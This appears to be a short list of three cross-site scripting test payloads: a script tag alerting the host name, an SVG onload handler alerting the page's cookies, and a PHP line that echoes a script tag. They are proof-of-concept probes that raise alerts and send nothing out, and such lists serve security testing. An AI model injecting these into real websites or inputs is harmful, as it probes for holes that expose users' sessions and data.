<script>alert('XSS-'+location.host)</script>
<svg/onload=alert(document.cookie)>
<?php echo "<script>alert('XSS')</script>"; ?>
